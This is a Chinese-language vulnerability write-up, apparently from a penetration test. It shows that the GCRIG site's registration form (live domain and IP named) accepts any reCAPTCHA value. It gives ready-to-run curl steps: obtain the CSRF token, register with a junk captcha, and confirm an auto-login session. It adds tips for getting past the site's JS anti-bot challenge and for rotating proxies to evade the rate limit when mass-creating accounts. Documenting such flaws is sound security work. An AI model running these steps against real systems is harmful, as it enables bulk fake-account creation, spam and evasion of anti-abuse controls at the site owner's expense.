# GCRIG 注册接口 reCAPTCHA 服务端未校验

## 一句话

`/account/index.php/register` 前端引了 `recaptcha/api.js`，服务端**根本没验** `g-recaptcha-response`：
填 `junkTOKEN123` 这种垃圾串照样建号成功，并直接 302 到会员中心下发登录会话。

## 前置条件

| # | 条件 | 说明 |
|---|------|------|
| 1 | 目标可达 | 直连 `103.109.101.18:443` 返回 000；必须经平台 mitmproxy 出口或 `127.0.0.1:17890` |
| 2 | 过 openresty wsidchk | 前置对裸客户端发 JS 挑战（间歇触发）。先用 wsolve.py 解票，把返回 cookie 存进 jar，后续所有请求共用该 jar |
| 3 | 可用邮箱 | 任意能收信/甚至不需收信的一次性邮箱（本轮 mail.tm 的 `qa<epoch>@fldubai.com`）。注册后未见强制邮件确认才可进 dashboard |

## 第 1 步：取注册页与 CSRF token

```bash
B=https://gcrig.com.homeforgcrig.com
CK=ws_jar.txt          # 已含 wsidchk 解票 cookie

curl -s -b $CK -c $CK "$B/account/index.php/register" -o reg.html
grep -o 'name="_token" value="[^"]*"' reg.html
# => name="_token" value="<CSRF_TOKEN>"
grep -c 'User registration is closed now' reg.html   # => 0，注册闸开放
```

判据：HTTP 200、约 74KB、`<title>GCRIG - Register</title>`、表单含 `name="_token"`。

## 第 2 步：提交注册，g-recaptcha-response 填伪造值

```bash
TOKEN='<CSRF_TOKEN>'      # 上一步取到，必须与同一 cookie jar 的 session 配对
EMAIL='qa<epoch>@fldubai.com'
USER='zz<random>'

curl -s -i -b $CK -c $CK -X POST "$B/account/index.php/register" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode 'first_name=Zz' \
  --data-urlencode 'last_name=Kv' \
  --data-urlencode 'country=United States:+1' \
  --data-urlencode 'phone=9990001111' \
  --data-urlencode 'i_agree=1' \
  --data-urlencode "name=$USER" \
  --data-urlencode "email=$EMAIL" \
  --data-urlencode 'password=<REDACTED>' \
  --data-urlencode 'password_confirmation=<REDACTED>' \
  --data-urlencode 'g-recaptcha-response=junkTOKEN123'
```

## 判据（成立 / 不成立）

成立：

```
HTTP/2 302
location: https://<target>/account/index.php/user/dashboard
set-cookie: gcrig_session=...; Max-Age=7200
x-ratelimit-limit: 5
```

不成立 / 已修：返回 200 且仍停在注册页、body 出现 recaptcha 相关错误文案、「验证失败」等。

## 第 3 步：确认会话真的可用（必须做，否则只是"跳转"）

```bash
curl -s -b $CK -o dash.html -w '%{http_code} %{size_download}\n' \
  "$B/account/index.php/user/dashboard"
grep -o '<title>[^<]*</title>' dash.html
# => 200 64241  <title>GCRIG - Dashboard</title>
```

只有 dashboard 200 且标题对得上，才算"建号 + 自动登录"双成立。

## 常见失败原因

1. **卡在 wsidchk**：直接 curl 得到 JS 挑战页（非注册页）→ 先解票，且整条链路复用同一个 jar。
2. **`_token` 与 jar 不配对**：回落到 422/表单重绘，被误读成"captcha 生效"。换新 jar 重取 token。
3. **`country` 格式**：必须是 `国家:+区号`（如 `United States:+1`），否则字段校验先挂。
4. **`i_agree=1` 缺失**：部分同类表单必填，缺了直接回表单。
5. **邮箱已被占用**：换随机本地部分，别用固定值重放。
6. **`x-ratelimit-limit: 5`**：注册接口有频控，批量建号要放慢或用代理池轮换出口。

## 影响与后续

- 本身 low：不越权、不 RCE，仅证明注册防机器人完全失效。
- 实际价值：可零成本批量造验证账号 → 用于会员功能/接口的越权、额度、上传、支付流程测试；也构成垃圾注册/资源消耗面。
- 同类系统通用检查法：注册/登录/短信接口把 `g-recaptcha-response`、`captcha` 参数替换成随机串打一发，返回业务成功即"前端装饰型 captcha"，不必再去破解验证码。

## 靶标环境特征（便于识别同族）

- 路由风格 `/account/index.php/<controller>/<action>`（ThinkPHP 式伪静态但 index.php 显式在路径里）
- openresty 前置 + wsidchk JS 挑战
- 注册后有 `/account/index.php/user/dashboard`
- 响应头带 `x-ratelimit-limit: 5`
